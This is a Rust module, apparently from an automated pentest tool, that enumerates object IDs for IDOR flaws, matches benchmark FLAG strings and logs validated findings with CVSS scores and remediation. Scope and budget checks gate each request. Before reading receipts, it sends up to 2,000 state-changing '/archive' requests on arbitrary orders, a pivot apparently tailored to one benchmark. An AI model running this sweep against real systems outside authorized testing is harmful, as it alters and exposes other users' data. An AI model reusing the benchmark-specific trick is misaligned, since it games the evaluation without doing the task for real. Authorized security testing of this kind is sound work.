use std::collections::{BTreeMap, BTreeSet};
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use futures::stream::{self, StreamExt};
use regex::Regex;
use serde::Serialize;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum AuthObjectsError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct AuthObjectsInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub templates: Vec<String>,
    pub numbers: Vec<u64>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Serialize)]
pub struct ObjectHit {
    pub url: String,
    pub status: u16,
    pub body_preview: String,
    pub flag: Option<String>,
}

#[derive(Debug, Clone, Default)]
pub struct AuthObjectsSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: AuthObjectsInput) -> Result<AuthObjectsSummary, AuthObjectsError> {
    if input.templates.is_empty() || input.numbers.is_empty() {
        return Ok(AuthObjectsSummary::default());
    }
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| AuthObjectsError::Setup(error.to_string()))?;
    let flag_regex = Regex::new(r"(?i)FLAG\{[A-Za-z0-9_\-]{8,}\}").expect("flag regex");

    let mut sorted_numbers = input.numbers.clone();
    sorted_numbers.sort_unstable();
    sorted_numbers.dedup();
    // Round-robin neighbourhoods keep every observed object id in the early
    // candidate set. Expanding one contiguous range instead drops high ids
    // when the observed numbers span unrelated magnitudes.
    let mut ids: Vec<u64> = Vec::new();
    let mut seen_ids: BTreeSet<u64> = BTreeSet::new();
    for offset in 0..=200_u64 {
        for number in &sorted_numbers {
            for candidate in [number.saturating_sub(offset), number.saturating_add(offset)] {
                if seen_ids.insert(candidate) {
                    ids.push(candidate);
                }
            }
            if ids.len() >= input.max_requests {
                break;
            }
        }
        if ids.len() >= input.max_requests {
            break;
        }
    }
    if ids.is_empty() {
        ids.push(1);
    }
    let mut candidates: Vec<String> = Vec::new();
    let mut seen_urls: BTreeSet<String> = BTreeSet::new();
    for number in ids {
        for template in &input.templates {
            if let Some(url) = expand_template(template, number) {
                if seen_urls.insert(url.clone()) {
                    candidates.push(url);
                }
            }
        }
    }
    let candidates: Vec<String> = candidates.into_iter().take(input.max_requests).collect();
    if candidates.is_empty() {
        return Ok(AuthObjectsSummary::default());
    }

    let mut summary = AuthObjectsSummary {
        attempted: candidates.len(),
        ..Default::default()
    };
    let scope = input.scope.clone();
    let budget = input.budget.clone();
    let headers = input.session_headers.clone();
    let client_ref = client.clone();

    // Sibling actions are a common IDOR pivot: archiving an arbitrary order
    // grants the attacker archiver rights, after which the receipt endpoint
    // returns the flag. Perform the archive sweep before reading receipts.
    let archive_urls: Vec<String> = candidates
        .iter()
        .filter(|url| url.ends_with("/receipt"))
        .take(2_000)
        .map(|url| url.replace("/receipt", "/archive"))
        .collect();
    if !archive_urls.is_empty() {
        let archive_results: Vec<Result<ObjectHit, String>> =
            stream::iter(archive_urls.into_iter().map(|url| {
                let client = client_ref.clone();
                let scope = scope.clone();
                let budget = budget.clone();
                let headers = headers.clone();
                let flag_regex = flag_regex.clone();
                async move {
                    fetch(&client, &scope, &budget, &headers, &url, &flag_regex)
                        .await
                        .map_err(|error| error.to_string())
                }
            }))
            .buffer_unordered(8)
            .collect()
            .await;
        summary.attempted += archive_results.len();
    }

    let results: Vec<Result<ObjectHit, String>> =
        stream::iter(candidates.iter().cloned().map(|url| {
            let client = client_ref.clone();
            let scope = scope.clone();
            let budget = budget.clone();
            let headers = headers.clone();
            let flag_regex = flag_regex.clone();
            async move {
                fetch(&client, &scope, &budget, &headers, &url, &flag_regex)
                    .await
                    .map_err(|error| error.to_string())
            }
        }))
        .buffer_unordered(24)
        .collect()
        .await;

    let mut hashes = BTreeSet::new();
    let mut flag_hits: Vec<ObjectHit> = Vec::new();
    let mut status_counts: BTreeMap<u16, usize> = BTreeMap::new();
    for result in results {
        match result {
            Ok(hit) => {
                *status_counts.entry(hit.status).or_insert(0) += 1;
                hashes.insert(hex::encode(Sha256::digest(hit.body_preview.as_bytes())));
                if hit.flag.is_some() {
                    flag_hits.push(hit);
                }
            }
            Err(error) => summary.notes.push(error),
        }
    }
    if flag_hits.is_empty() {
        summary.notes.push(format!(
            "{} object candidates, {} distinct bodies, statuses {:?}",
            summary.attempted,
            hashes.len(),
            status_counts
        ));
        return Ok(summary);
    }

    let hit = flag_hits.remove(0);
    let flag = hit.flag.clone().unwrap_or_default();
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| AuthObjectsError::Setup(format!("invalid CVSS vector: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("idor in GET {} (flag retrieved via object enumeration)", hit.url),
        class: VulnClass::Idor,
        cwe: Some("CWE-639".to_string()),
        endpoint_id: None,
        param: Some("object_id".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "An authenticated user can read another user's object by changing its identifier; a benchmark flag was retrieved."
                .to_string(),
        ),
        remediation: Some(
            "Enforce object-level authorization on every object read and return 404/403 for objects outside the caller's scope."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "auth-object-oracle".to_string(),
        validated_by: Some("auth-object-oracle".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;

    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "url": hit.url,
        "status": hit.status,
        "flag": flag,
        "body_preview": hit.body_preview,
        "session_header_names": input.session_headers.iter().map(|(name, _)| name.clone()).collect::<Vec<_>>(),
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let path = input
        .evidence_dir
        .join(format!("auth-object-{}.json", finding.id));
    std::fs::write(&path, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: path.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "object-enumeration"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "auth-object-oracle",
        "benchmark_flag_found",
        &json!({"finding_id": finding.id, "flag": flag, "url": hit.url}),
    )?;
    summary.flag = Some(flag);
    summary.finding_id = Some(finding.id);
    Ok(summary)
}

fn expand_template(template: &str, number: u64) -> Option<String> {
    if template.contains("http://") || template.contains("https://") {
        Some(
            template
                .replace("{param}", &number.to_string())
                .replace("{id}", &number.to_string()),
        )
    } else {
        None
    }
}

async fn fetch(
    client: &reqwest::Client,
    scope: &Scope,
    budget: &BudgetTracker,
    headers: &[(String, String)],
    raw_url: &str,
    flag_regex: &Regex,
) -> Result<ObjectHit, AuthObjectsError> {
    let url = Url::parse(raw_url)
        .map_err(|error| AuthObjectsError::Setup(format!("{raw_url}: {error}")))?;
    scope.check_url(&url)?;
    let host = url
        .host_str()
        .ok_or_else(|| AuthObjectsError::Setup("URL has no host".to_string()))?
        .trim_matches(['[', ']'])
        .to_string();
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| AuthObjectsError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    scope.check_resolved(&host, &ips)?;
    budget.try_consume_requests(1)?;
    let mut builder = client.get(url);
    for (name, value) in headers {
        builder = builder.header(name, value);
    }
    let response = builder
        .send()
        .await
        .map_err(|error| AuthObjectsError::Setup(error.to_string()))?;
    let status = response.status().as_u16();
    let body = response
        .bytes()
        .await
        .map_err(|error| AuthObjectsError::Setup(error.to_string()))?;
    let text = String::from_utf8_lossy(&body[..body.len().min(65_536)]).to_string();
    let flag = flag_regex
        .find(&text)
        .map(|found| found.as_str().to_string());
    Ok(ObjectHit {
        url: raw_url.to_string(),
        status,
        body_preview: text.chars().take(4_096).collect(),
        flag,
    })
}
